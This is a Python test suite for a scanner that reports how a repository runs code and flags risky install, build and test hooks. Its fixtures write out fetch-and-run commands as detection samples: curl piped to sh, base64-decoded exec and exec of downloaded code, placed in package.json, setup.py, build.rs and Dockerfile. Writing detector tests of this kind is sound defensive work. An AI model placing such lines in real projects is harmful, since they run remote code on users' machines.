# Copyright 2026 Chad Cloes
# SPDX-License-Identifier: Apache-2.0
"""How a repo runs code: the files in shallnotparse/languages/, tried on the samples of the map and in tests/languages/."""
import contextlib
import importlib.util
import io
import json
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

HOME = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(HOME), str(HOME / "tests")]
sys.dont_write_bytecode = True

import shallnotparse  # noqa: E402
from shallnotparse.execution import READY_MADE, WHEN, load_languages  # noqa: E402
from shallnotparse.output import print_text  # noqa: E402

LANGUAGES = load_languages()
MAP = {path.stem: json.loads(path.read_text(encoding="utf-8")) for path in sorted((HOME / "research" / "execution").glob("[!_]*.json"))}
SAMPLES = {path.stem: importlib.import_module("languages." + path.stem) for path in sorted((HOME / "tests" / "languages").glob("[!_]*.py"))}
OURS = {"repo-program", "build-download", "language-handoff"}


def scan(files):
    """Scan a repo that holds these files."""
    with tempfile.TemporaryDirectory() as folder:
        for name, content in files.items():
            path = Path(folder, name)
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(content if isinstance(content, bytes) else content.encode())
        return shallnotparse.scan(folder)


def rules(report):
    return {finding["rule"] for finding in report["findings"]}


def said(quiet, command):
    """True if the words of a harmless-looking command stand in this order in a command that the map has tried."""
    words = iter(command.replace("python-zig", "zig").replace(";", " ").split())
    return all(word in words for word in quiet.split())


class LikeTheMap(unittest.TestCase):
    """The map and the check can't say different things."""

    def test_each_language_has_its_three_files(self):
        self.assertEqual(sorted(LANGUAGES), sorted(MAP))
        self.assertEqual(sorted(LANGUAGES), sorted(SAMPLES))
        self.assertEqual({name: language.title for name, language in LANGUAGES.items()}, {name: data["title"] for name, data in MAP.items()})

    def test_every_way_has_a_line_or_a_reason(self):
        for name, language in LANGUAGES.items():
            listed = {way for _, way, *_ in language.ways} | {way for way, *_ in language.rules.values()}
            with self.subTest(name):
                self.assertEqual(sorted(listed | set(language.not_listed)), sorted(way["id"] for way in MAP[name]["ways"]))
                self.assertEqual(listed & set(language.not_listed), set())

    def test_the_time_is_one_that_the_map_gives(self):
        for name, language in LANGUAGES.items():
            stages = {way["id"]: way["when"] for way in MAP[name]["ways"]}
            for way, when in [entry[1:3] for entry in language.ways] + [rule[:2] for rule in language.rules.values()]:
                with self.subTest(way):
                    self.assertIn({"any": "look"}.get(when, when), stages[way])

    def test_samples_of_the_map(self):
        for name, language in LANGUAGES.items():
            for way in MAP[name]["ways"]:
                if not way["sample"] or way["id"] in language.not_listed or way["id"] in ("git-hooks", "git-config"):  # those two are made by `git init`
                    continue
                with self.subTest(way["id"]):
                    lines = [line for line in scan(way["sample"]["files"])["runs_code"]["ways"] if line["way"] == way["id"]]
                    self.assertTrue(lines, "not in the report")
                    for quiet in {line["quiet"] for line in lines} - {None}:
                        self.assertTrue(any(said(quiet, command) for command in way["sample"]["ran"]), "the map hasn't tried `%s`" % quiet)


class Samples(unittest.TestCase):
    """Each language, on the samples in tests/languages/."""

    def test_shown(self):
        for name, samples in SAMPLES.items():
            for way, when, files in samples.SHOWN:
                with self.subTest(way, files=files):
                    lines = scan(files)["runs_code"]["ways"]
                    self.assertIn((LANGUAGES[name].title, way, when), {(line["language"], line["way"], line["when"]) for line in lines})

    def test_warnings(self):
        for name, samples in SAMPLES.items():
            for rule, files in samples.WARNS:
                with self.subTest(name, files=files):
                    report = scan(files)
                    self.assertIn(rule, rules(report))
                    self.assertLess(report["score"], 100)

    def test_no_false_warnings(self):
        for name, samples in SAMPLES.items():
            for files in samples.QUIET:
                with self.subTest(name, files=files):
                    self.assertEqual(rules(scan(files)) & (OURS | {"git-config"}), set())

    def test_normal_handoffs(self):
        for name, samples in SAMPLES.items():
            for to, when, files in samples.HANDS_OFF:
                with self.subTest(name, files=files):
                    report = scan(files)
                    self.assertIn((LANGUAGES[name].short, LANGUAGES[to].short, when, True),
                                  {(line["from"], line["to"], line["when"], line["normal"]) for line in report["runs_code"]["handoffs"]})
                    self.assertNotIn("language-handoff", rules(report))

    def test_nothing_is_untested(self):
        """Every line of a file in languages/ is used by a sample."""
        for name, language in LANGUAGES.items():
            samples, lines, notes, unusual = SAMPLES[name], set(), set(), set()
            files = [way["sample"]["files"] for way in MAP[name]["ways"] if way["sample"]]
            files += [sample[-1] for sample in samples.SHOWN + samples.WARNS + samples.HANDS_OFF] + samples.QUIET
            for report in map(scan, files):
                lines |= {(line["way"], line["when"], line["what"]) for line in report["runs_code"]["ways"]}
                notes |= {(line["to"], line["what"]) for line in report["runs_code"]["handoffs"] if line["from"] == language.short}
                unusual |= {line["what"] for line in report["runs_code"]["handoffs"] if line["from"] == language.short and not line["normal"]}
            with self.subTest(name):
                self.assertEqual({(way, when, what) for _, way, when, what, *_ in language.ways} - lines, set())
                self.assertEqual({(LANGUAGES[to].short, what) for _, to, _, _, what in language.normal} - notes, set())
                if language.calls:
                    self.assertTrue(any(what.startswith("Starts ") for _, what in notes), "no sample starts another language")
                if language.loads:
                    self.assertIn((READY_MADE, "Loads a compiled file from the repo"), notes)


class Rules(unittest.TestCase):
    def test_a_build_file_alone_costs_nothing(self):
        for name, content in (("build.rs", "fn main() {}\n"), ("Makefile", "all:\n\ttouch x\n"), ("conftest.py", ""), ("build.gradle", "")):
            self.assertEqual(scan({name: content, "a.txt": "a"})["score"], 100, name)

    def test_riskiest_first(self):
        report = scan({"Makefile": "all:\n", "conftest.py": "", "setup.py": "", ".yarnrc.yml": "yarnPath: a.cjs\n", "justfile": "a:\n",
                       ".vscode/tasks.json": '{"tasks": [{"command": "x", "runOptions": {"runOn": "folderOpen"}}]}', ".mcp.json": '{"mcpServers": {"a": {"command": "x"}}}'})
        self.assertEqual([line["when"] for line in report["runs_code"]["ways"]], ["open", "agent", "any", "install", "build", "test", "run"])

    def test_one_finding_for_one_thing(self):
        """A more exact finding takes the place of the vaguer one."""
        self.assertEqual(rules(scan({"setup.py": "subprocess.run(['node', 'x.js'])\n"})), {"language-handoff"})
        self.assertEqual(rules(scan({"package.json": '{"scripts": {"postinstall": "python3 x.py"}}'})), {"language-handoff"})
        both = scan({"package.json": '{"scripts": {"preinstall": "node a.js", "postinstall": "python3 x.py"}}'})
        self.assertEqual(rules(both), {"language-handoff", "install-script"})
        self.assertEqual(sum(line["way"] == "npm-root-scripts" for line in both["runs_code"]["ways"]), 2)

    def test_severity(self):
        get = "subprocess.run(['curl', '-o', 'x', URL])\nos.chmod('x', 0o755)\nsubprocess.run(['./x'])\n"
        self.assertEqual(scan({"setup.py": get})["grade"], "C")
        self.assertEqual(rules(scan({"get.py": get})), set())
        self.assertEqual([f["severity"] for f in scan({"docs/conf.py": get})["findings"]], ["medium"])
        self.assertEqual([f["severity"] for f in scan({"tests/conftest.py": get})["findings"]], ["high"])  # where pytest looks for it
        self.assertEqual(rules(scan({"get.py": get, "a.go": "//go:generate python3 get.py\n"})), set())  # only when you ask for it
        both = scan({"get.py": get, "a.go": "//go:generate python3 get.py\n", "package.json": '{"scripts": {"install": "python3 get.py"}}'})
        self.assertIn("build-download", rules(both))
        self.assertEqual([f["severity"] for f in scan({"tests/conftest.py": "os.system('node x.js')\n"})["findings"]], ["low"])

    def test_downloaded_or_decoded_code_that_runs_by_itself(self):
        pipe = "curl -s https://example.invalid/a | sh"
        quoted = 'sh -c "$(curl -s https://example.invalid/a)"'
        for severity, rule, files in (
            ("high", "pipe-to-shell", {"build.rs": 'Command::new("sh").arg("-c").arg("%s");' % pipe}),
            ("high", "pipe-to-shell", {"setup.py": "import subprocess\nsubprocess.run('%s', shell=True)\n" % pipe}),
            ("high", "pipe-to-shell", {"package.json": json.dumps({"scripts": {"postinstall": pipe}})}),
            ("high", "pipe-to-shell", {"package.json": json.dumps({"scripts": {"install": quoted}}, indent=2)}),
            ("high", "pipe-to-shell", {"composer.json": json.dumps({"scripts": {"post-install-cmd": pipe}})}),
            ("high", "pipe-to-shell", {"a.csproj": '<Exec Command="%s" />' % pipe}),
            ("high", "pipe-to-shell", {"tests/get.sh": pipe, ".pre-commit-config.yaml": "  entry: sh tests/get.sh\n"}),
            ("medium", "pipe-to-shell", {"Makefile": "all:\n\t%s\n" % pipe}),
            ("medium", "pipe-to-shell", {"justfile": "a:\n  %s\n" % pipe}),
            ("medium", "pipe-to-shell", {"Dockerfile": "RUN %s\n" % pipe}),
            ("medium", "pipe-to-shell", {".devcontainer/devcontainer.json": json.dumps({"postCreateCommand": pipe})}),
            ("medium", "pipe-to-shell", {"package.json": json.dumps({"scripts": {"test": pipe}})}),
            ("medium", "pipe-to-shell", {"install.sh": pipe}),
            ("low", "pipe-to-shell", {"examples/Makefile": "all:\n\t%s\n" % pipe}),
            ("high", "decode-and-run", {"setup.py": "exec(base64.b64decode('YQ=='))\n"}),
            ("high", "decode-and-run", {"tests/conftest.py": "exec(base64.b64decode('YQ=='))\n"}),
            ("high", "build-download", {"setup.py": "exec(urlopen('https://example.invalid/a').read())\n"}),
            ("high", "build-download", {"setup.py": "code = urlopen('https://example.invalid/a').read()\nexec(code)\n"}),
            ("high", "build-download", {"build.rs": 'Command::new("curl").args(["-o", "/tmp/a", URL]);\nCommand::new("sh").arg("/tmp/a");'}),
            ("medium", "setup-py", {"setup.py": "exec(open('version.py').read())\nurlopen(URL)\n"}),
        ):
            with self.subTest(files=files):
                self.assertEqual([(f["severity"], f["rule"]) for f in scan(files)["findings"]], [(severity, rule)])

    def test_main_language(self):
        report = scan({"a.py": "a = 1\n" * 30, "b.rs": "// b\n" * 10, "docs/c.js": "c()\n" * 999})
        self.assertEqual(list(report["runs_code"]["languages"]), ["Python", "Rust"])
        self.assertEqual(sum(report["runs_code"]["languages"].values()), 100)

    def test_secrets_and_control_characters(self):
        report = scan({"go.go": "//go:generate curl --token ghp_%s \x1b[31m\n" % ("a1" * 18)})
        command = report["runs_code"]["ways"][0]["command"]
        self.assertNotIn("ghp_a1", command)
        self.assertNotIn("\x1b", command)

    def test_any_type_in_json(self):
        for name in ("package.json", "composer.json", "global.json", "devcontainer.json"):
            for value in ("null", "[]", "3", '{"scripts": 3, "sdk": 3, "config": 3, "allowScripts": 3, "trustedDependencies": "a", "postCreateCommand": 3}',
                          '{"scripts": {"install": 3, "post-x": {"a": 1}}, "sdk": {"paths": [3, null]}, "trustedDependencies": [3]}', "{"):
                scan({name: value, "a.txt": "a"})

    def test_hostile_text_is_read_in_time(self):
        pieces = ("subprocess.run(", "[[[[ ", "curl -", "chmod ", "a/", "&& ", "../", "<Exec ", "(eval ", "{{", "plugins:\n  - ", "\t", "`", '"')
        texts = [piece * (400_000 // len(piece)) for piece in pieces]
        names = ("setup.py", "a.js", "a.csproj", ".yarnrc.yml", "mise.toml", "Makefile", "a.go", "a.rb", "build.gradle", "CMakeLists.txt", ".dir-locals.el", "dune")
        start = time.monotonic()
        for name in names:
            scan({"%d/%s" % (number, name): text for number, text in enumerate(texts)})
        self.assertLess(time.monotonic() - start, 120)

    def test_mistakes_in_a_language_file(self):
        language = LANGUAGES["rust"]
        with self.assertRaisesRegex(ValueError, "must be one of"):
            language.program("x", "sometimes", "a", "a")
        with self.assertRaisesRegex(ValueError, "unknown severity"):
            language.setting("x", "open", "a", "a", "(a)", warn=("bad", "a", "a"))


class Docs(unittest.TestCase):
    """docs/code-execution.md and docs/adding-a-language.md say what the code does."""

    def read(self, name):
        return (HOME / "docs" / name).read_text(encoding="utf-8")

    def test_tables(self):
        spec = importlib.util.spec_from_file_location("update", str(HOME / "docs" / "update-code-execution.py"))
        update = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(update)
        page = self.read("code-execution.md")
        self.assertTrue(page == update.updated(page), "run: python3 -I docs/update-code-execution.py")

    def test_number_of_languages(self):
        self.assertEqual(set(re.findall(r"(\d+) languages and tools", (HOME / "README.md").read_text(encoding="utf-8"))), {str(len(LANGUAGES))})

    def test_ranking(self):
        named = re.findall(r"^\d\. \*\*(.{1,80}?)[:.,]?\*\*", self.read("code-execution.md"), re.M)
        self.assertEqual(len(named), len(WHEN))
        for name, title in zip(named, WHEN.values()):
            self.assertTrue(title.startswith(name), (name, title))

    def test_example_report(self):
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            print_text(scan({".yarnrc.yml": "yarnPath: .yarn/yarn.cjs\n", "Makefile": "all:\n", "b/Makefile": "all:\n", "build.js": "// Made by hand\nconst a = 1;\n",
                             "setup.py": "import subprocess\n\nsubprocess.check_call(['node', 'build.js'])\n"}))
        self.assertIn(re.search(r"```text\n(.*?)```", self.read("code-execution.md"), re.S).group(1), output.getvalue())

    def test_example_language(self):
        """The guide's example finds its own samples."""
        code, samples = re.findall(r"```python\n(.*?)```", self.read("adding-a-language.md"), re.S)
        wanted = {}
        exec(samples, wanted)  # noqa: S102 - our own guide
        with tempfile.TemporaryDirectory() as folder:
            shutil.copytree(str(HOME / "shallnotparse"), folder + "/shallnotparse", ignore=shutil.ignore_patterns("__pycache__"))
            Path(folder, "shallnotparse", "languages", "lua.py").write_text(code, encoding="utf-8")

            def report(files):
                with tempfile.TemporaryDirectory() as repo:
                    for name, text in files.items():
                        Path(repo, name).write_text(text, encoding="utf-8")
                    result = subprocess.run([sys.executable, "-c", "import json, sys, shallnotparse; print(json.dumps(shallnotparse.scan(sys.argv[1])))", repo],
                                            cwd=folder, stdout=subprocess.PIPE, check=True)
                return json.loads(result.stdout)

            for way, when, files in wanted["SHOWN"]:
                self.assertIn((way, when), [(line["way"], line["when"]) for line in report(files)["runs_code"]["ways"]])
            for rule, files in wanted["WARNS"]:
                self.assertIn(rule, rules(report(files)))
            for files in wanted["QUIET"]:
                self.assertEqual(rules(report(files)), set())
            for to, when, files in wanted["HANDS_OFF"]:
                self.assertIn(("Lua", LANGUAGES[to].short, when, True), [(h["from"], h["to"], h["when"], h["normal"]) for h in report(files)["runs_code"]["handoffs"]])


class Printed(unittest.TestCase):
    def text(self, files, show_all=False):
        output = io.StringIO()
        with contextlib.redirect_stdout(output):
            print_text(scan(files), show_all)
        return output.getvalue()

    def test_section(self):
        text = self.text({"setup.py": "subprocess.run(['node', 'x.js'])\n", "x.js": "x()\n", "Makefile": "all:\n", "b/Makefile": "all:\n"})
        for line in ("How this repo runs code, riskiest first:\n\n  On install\n    - setup.py: pip and uv run it",
                     "    - Makefile and 1 more: Make runs it\n", "  3 of these files are programs or name one in the repo.",
                     "    - UNUSUAL: Python hands off to JavaScript, on install: setup.py:1\n"):
            self.assertIn(line, text)
        self.assertLess(text.index("How this repo runs code"), text.index("Findings:"))

    def test_nothing_found(self):
        self.assertIn("How this repo runs code: no way that this scan knows.", self.text({"a.txt": "a"}))

    def test_long_list_is_cut(self):
        files = {"%s/%s" % (n, name): "x" for n in range(3) for name in (
            "setup.py", "Makefile", "build.rs", "Gemfile", "Rakefile", "mix.exs", "conftest.py", "Podfile", "Package.swift", "build.zig", "CMakeLists.txt",
            "Vagrantfile", "SConstruct", "conanfile.py")}
        self.assertIn("2 more kinds not listed; use --all.", self.text(files))
        self.assertEqual(self.text(files, True).count(": Make runs it"), 3)

    def test_every_time_has_a_heading(self):
        self.assertEqual(list(WHEN), ["open", "agent", "any", "install", "build", "test", "git", "run"])


if __name__ == "__main__":
    unittest.main()
